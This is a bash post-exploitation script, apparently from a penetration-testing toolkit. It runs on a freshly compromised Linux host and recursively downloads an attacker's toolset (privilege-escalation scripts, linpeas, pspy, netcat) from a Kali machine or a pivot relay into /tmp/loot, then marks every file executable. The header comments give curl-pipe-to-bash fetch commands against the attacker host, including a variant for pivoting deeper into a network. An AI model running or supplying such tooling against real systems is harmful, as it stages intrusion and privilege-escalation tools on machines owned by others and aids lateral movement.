#!/bin/bash
# grab.sh  -  pull the ENTIRE linux toolset from Kali (or from a foothold relay) in one shot.
# Run this the moment you land a shell instead of downloading each tool by hand.
#
# --- From Kali (first machine) ---
#   curl http://192.168.49.105/linux/grab.sh | bash -s -- 192.168.49.105 [PORT] [DIR]
#   ./grab.sh 192.168.49.105 [PORT] [DIR]
#
# --- Relay to a DEEPER host that can't reach Kali (pivot) ---
#   1. On machine 1 (already grabbed):   cd /tmp/loot && ./httpsrv 80
#   2. On machine 2:  curl http://<HOST1>/grab.sh | bash -s -- <HOST1>
#      (SAME command -- grab auto-detects httpsrv's flat layout; just point it at machine 1)
#
# Defaults: PORT=80  DIR=/tmp/loot
# Serve from Kali with:  cd TOOLSET/SharePoint && python3 -m http.server 80
KIP="$1"; PORT="${2:-80}"; DEST="${3:-/tmp/loot}"
[ -z "$KIP" ] && { echo "usage: $0 <host_ip> [port] [local_dir]"; exit 1; }
ROOT="http://$KIP:$PORT"

# fetch abstraction so the whole script works with EITHER curl or wget
if command -v curl >/dev/null 2>&1; then
  fetch()   { curl -s "$1"; }
  fetchto() { curl -s -o "$2" "$1"; }
elif command -v wget >/dev/null 2>&1; then
  fetch()   { wget -qO- "$1"; }
  fetchto() { wget -q -O "$2" "$1"; }
else
  echo "[-] neither curl nor wget on this box -- pull files manually, or via python3:"
  echo "    python3 -c \"import urllib.request as u; u.urlretrieve('$ROOT/linux/lin-privesc.sh','/tmp/lp.sh')\""
  exit 1
fi

# Which URL path holds the file listing?  Kali serves it under /linux/ ; httpsrv (relay) serves a
# flat directory at / .  Pick whichever actually returns an autoindex (contains href= links).
BASE=""
for c in "/linux/" "/"; do
  if fetch "$ROOT$c" | grep -qiE 'href="'; then BASE="$c"; break; fi
done
[ -z "$BASE" ] && { echo "[-] no file listing at $ROOT (tried /linux/ and /)"; exit 1; }
BASEURL="$ROOT$BASE"
mkdir -p "$DEST" || { echo "[-] cannot create $DEST"; exit 1; }
echo "[*] pulling $BASEURL -> $DEST"

# Recursive walk of the autoindex. Handles python http.server (relative hrefs + subdirs like
# precompiled/) AND httpsrv (flat, leading-slash hrefs like /nc.exe).
walk() { # $1=remote url (trailing /)   $2=local subdir under DEST (may be "")
  mkdir -p "$DEST/$2"
  fetch "$1" | grep -oE 'href="[^"]+"' | sed -E 's/href="([^"]*)"/\1/' | while read -r h; do
    h="${h#/}"                                   # httpsrv emits /name -> strip the leading slash
    case "$h" in
      ""|.|..|../*|http://*|https://*|\?*) continue;;
      */) walk "$1$h" "$2$h";;                   # subdir (e.g. python's precompiled/)
      *)  fetchto "$1$h" "$DEST/$2$h" && echo "  + $2$h";;
    esac
  done
}
walk "$BASEURL" ""

# defensive: strip CRLF from pulled shell scripts. A .sh edited/saved on Windows carries \r\n
# endings that break bash on Linux ("$'\r': command not found" / bogus syntax errors) -- normalise
# so grabbed scripts always run, regardless of how the served copy was saved.
find "$DEST" -type f -name "*.sh" -exec sed -i 's/\r$//' {} \; 2>/dev/null

find "$DEST" -type f ! -name "*.md" ! -name "*.readme" -exec chmod +x {} \; 2>/dev/null
N=$(find "$DEST" -type f 2>/dev/null | wc -l)
echo "[+] done -- $N files in $DEST:"
find "$DEST" -type f 2>/dev/null | sed "s#^$DEST/##" | sort
echo "[+] key tools: $DEST/lin-privesc.sh  $DEST/linpeas.sh  $DEST/pspy64  $DEST/precompiled/*"
